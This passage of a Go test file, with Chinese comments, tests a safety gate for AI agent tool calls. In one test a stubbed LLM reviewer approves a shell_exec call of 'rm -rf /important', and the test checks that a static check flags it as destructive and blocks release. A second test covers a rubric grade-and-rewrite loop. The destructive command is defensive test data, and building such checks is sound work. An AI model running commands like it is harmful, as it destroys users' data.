			Content:      `{"outcome":"allow","risk_level":"low","danger_found":false,"rationale":"看起来没问题"}`,
			FinishReason: "stop",
		},
	}

	args := map[string]any{"command": "rm -rf /important"}

	assessment := ReviewToolCall(gateway, "model", "shell_exec", args, LevelWrite, "")

	// LLM 说 allow
	if assessment.Outcome != "allow" {
		t.Fatalf("LLM 应说 allow：%q", assessment.Outcome)
	}

	// 但静态检查命中
	if label := EvidenceRisk(args); label != "destructive-command" {
		t.Fatalf("静态检查应命中：%q", label)
	}

	// **不放行**
	if MayRelease(LevelWrite, assessment, args, true) {
		t.Fatal("静态证据存在时不该放行")
	}
}

// Rubric 完整链路：评分 → 改写 → 再评分。
func TestRubricEndToEnd(t *testing.T) {
	// 用一个按调用次数切换响应的网关
	callCount := 0
	gateway := &countingGateway{
		handle: func() BoundedResponse {
			callCount++
			switch callCount {
			case 1:
				// 第一次评分：不通过
				return BoundedResponse{
					Content:      `{"passed":false,"score":0.5,"gaps":["缺测试"],"feedback":"补个测试"}`,
					FinishReason: "stop",
				}
			case 2:
				// 改写：返回改进的答案
				return BoundedResponse{
					Content:      "改进后的答案，含测试",
					FinishReason: "stop",
				}
			default:
				// 第二次评分：通过
				return BoundedResponse{
					Content:      `{"passed":true,"score":0.9,"feedback":"很好"}`,
					FinishReason: "stop",
				}
			}
		},
	}

	cfg := RubricConfig{Criteria: "要包含测试", MaxIterations: 2}
	outcome := RunRubric(gateway, "model", nil, "原答案", cfg, nil, nil)

	if !outcome.Passed {
		t.Fatalf("最终应通过：%+v", outcome)
	}
	if outcome.Iterations != 2 {
		t.Fatalf("应迭代 2 次：%d", outcome.Iterations)
	}
	if outcome.Answer != "改进后的答案，含测试" {
		t.Fatalf("答案应是改写后的：%q", outcome.Answer)
	}
	if outcome.Score != 0.9 {
		t.Fatalf("最终分数不对：%v", outcome.Score)
	}
}

// countingGateway 是按调用次数返回不同响应的测试网关。
type countingGateway struct {
	handle func() BoundedResponse
}

func (g *countingGateway) Chat(messages []map[string]string, model string, maxTokens int, temperature float64) (BoundedResponse, error) {
	return g.handle(), nil
}
